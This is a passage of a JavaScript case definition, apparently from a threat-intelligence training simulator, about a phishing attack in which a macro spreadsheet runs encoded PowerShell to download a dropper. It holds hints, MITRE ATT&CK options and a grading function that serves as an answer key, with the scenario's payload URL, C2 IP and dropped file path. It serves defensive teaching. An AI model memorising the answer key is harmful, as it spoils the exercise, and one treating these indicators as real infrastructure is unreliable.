            'Filter LogViewer for "powershell" or "EncodedCommand" (EVT-8011 / EVT-8012). Copy the Base64 string and run `base64 -d <string>` in Terminal, or paste it into Decoder and add the `From Base64` operation.'
        },
        {
          id: 'h8-3',
          question: 'How do I confirm the C2 IP and dropped file path?',
          reply:
            'Once decoded, you\'ll see the exact download URL (`hr-docs-portal.xyz/assets/hr_sync_agent.exe`) and output path (`C:\\Users\\Public\\hr_sync_agent.exe`). Check the next DNS/Network events in LogViewer (EVT-8013..8017) for the resolved IPv4 address.'
        }
      ]
    },

    evaluation: {
      recommendedTlp: 'TLP:AMBER',
      tlpOptions: [
        { value: 'TLP:CLEAR', label: 'TLP:CLEAR — Unlimited disclosure' },
        { value: 'TLP:GREEN', label: 'TLP:GREEN — Community-wide sharing' },
        { value: 'TLP:AMBER', label: 'TLP:AMBER — Limited organizational need-to-know' },
        { value: 'TLP:RED', label: 'TLP:RED — Named recipients only' }
      ],
      fields: [
        {
          key: 'attachmentHash',
          label: 'Malicious Attachment SHA-256',
          hint: 'Hash of Q4_Payroll_Adjustment_2026.xlsm',
          placeholder: '64-character hex SHA-256 hash',
          stixType: 'sha256'
        },
        {
          key: 'decodedUrl',
          label: 'Decoded Payload Download URL',
          hint: 'Full URL extracted from Base64 PowerShell cradle',
          placeholder: 'e.g. https://.../hr_sync_agent.exe',
          stixType: 'domain'
        },
        {
          key: 'c2Ip',
          label: 'Malicious C2 IP Address',
          hint: 'Resolved IPv4 for hr-docs-portal.xyz',
          placeholder: 'e.g. 91.134.x.x',
          stixType: 'ipv4'
        },
        {
          key: 'droppedFile',
          label: 'Dropped File Name / Path',
          hint: 'Executable written to disk by PowerShell',
          placeholder: 'e.g. C:\\Users\\Public\\...',
          stixType: 'artifact'
        }
      ],
      mitreOptions: [
        { id: 'T1566.001', name: 'Spearphishing Attachment', tactic: 'Initial Access', correct: true, reason: 'Spoofed payroll email delivered macro-enabled Q4_Payroll_Adjustment_2026.xlsm.' },
        { id: 'T1059.001', name: 'PowerShell', tactic: 'Execution', correct: true, reason: 'VBA macro spawned cmd.exe -> powershell.exe -EncodedCommand.' },
        { id: 'T1105', name: 'Ingress Tool Transfer', tactic: 'Command and Control', correct: true, reason: 'PowerShell downloaded hr_sync_agent.exe from hr-docs-portal.xyz (91.134.208.67).' },
        { id: 'T1114.003', name: 'Email Forwarding Rule', tactic: 'Collection', correct: false, reason: 'Distractor: No mailbox forwarding rule was created in this case.' },
        { id: 'T1021.002', name: 'SMB / Windows Admin Shares', tactic: 'Lateral Movement', correct: false, reason: 'Distractor: Activity remained confined to single host HR-WKSTN-11.' }
      ],
      evaluate: function (draft, normalize, normalizePayload) {
        const items = [];

        // 1. Attachment SHA-256
        const hashVal = String(draft.attachmentHash || '').trim().toLowerCase().replace(/^sha-?256:\s*/i, '');
        if (hashVal === XLSM_SHA256) {
          items.push({
            label: 'Malicious Attachment SHA-256',
            status: 'pass',
            detail: 'Accurate. Matches Q4_Payroll_Adjustment_2026.xlsm confirmed in Mail Client, VirusTotal, and Malware Sandbox.'
          });
        } else if (hashVal === DROPPER_SHA256) {
          items.push({
            label: 'Malicious Attachment SHA-256',
            status: 'warn',
            detail: 'That is the Stage-2 dropped executable (hr_sync_agent.exe) hash. Enter the SHA-256 of the initial .xlsm email attachment from Mail Client.'
          });
        } else {
          items.push({
            label: 'Malicious Attachment SHA-256',
            status: 'miss',
            detail: 'Copy the 64-character SHA-256 hash of Q4_Payroll_Adjustment_2026.xlsm from Mail Client or EVT-8009.'
          });
        }

        // 2. Decoded Payload URL
        const urlVal = normalizePayload(draft.decodedUrl || '');
        if (urlVal === 'https://hr-docs-portal.xyz/assets/hr_sync_agent.exe') {
          items.push({
            label: 'Decoded Payload Download URL',
            status: 'pass',
            detail: 'Accurate. Full payload URL extracted cleanly from the Base64 PowerShell command.'
          });
        } else if (urlVal.indexOf('hr-docs-portal.xyz') !== -1) {
          items.push({
            label: 'Decoded Payload Download URL',
            status: 'warn',
            detail: 'Correct domain, but include the full payload download URL (/assets/hr_sync_agent.exe) decoded from the PowerShell command.'
          });
        } else {
          items.push({
            label: 'Decoded Payload Download URL',
            status: 'miss',
            detail: 'Decode the PowerShell -EncodedCommand in Terminal (base64 -d) or Decoder (From Base64) to extract the download URL.'
          });
        }

        // 3. C2 IP Address
        const ipVal = normalize(draft.c2Ip || '');
        if (ipVal === '91.134.208.67') {
          items.push({
            label: 'Malicious C2 IP Address',
            status: 'pass',
            detail: 'Accurate. 91.134.208.67 (Strasbourg, FR) staged the dropper and received InfoStealer check-ins.'
          });
        } else {
          items.push({
            label: 'Malicious C2 IP Address',
            status: 'miss',
            detail: 'Check HR-WKSTN-11 DNS & Network logs (EVT-8013..8017) for the resolved IPv4 of hr-docs-portal.xyz.'
          });
        }

        // 4. Dropped File Name / Path
        const fileVal = normalizePayload(draft.droppedFile || '');
        if (
          fileVal === 'c:\\users\\public\\hr_sync_agent.exe' ||
          fileVal === 'hr_sync_agent.exe' ||
          fileVal.indexOf('hr_sync_agent.exe') !== -1
        ) {
          items.push({
            label: 'Dropped File Name / Path',
            status: 'pass',
            detail: 'Accurate. PowerShell wrote and executed C:\\Users\\Public\\hr_sync_agent.exe.'
          });
        } else {
          items.push({
            label: 'Dropped File Name / Path',
            status: 'miss',
            detail: 'Identify the dropped executable written to disk by the decoded PowerShell command (EVT-8015).'
          });
        }

        return items;
      }
    }
  };

  CTIOS.registerCase(case03);
})(window);
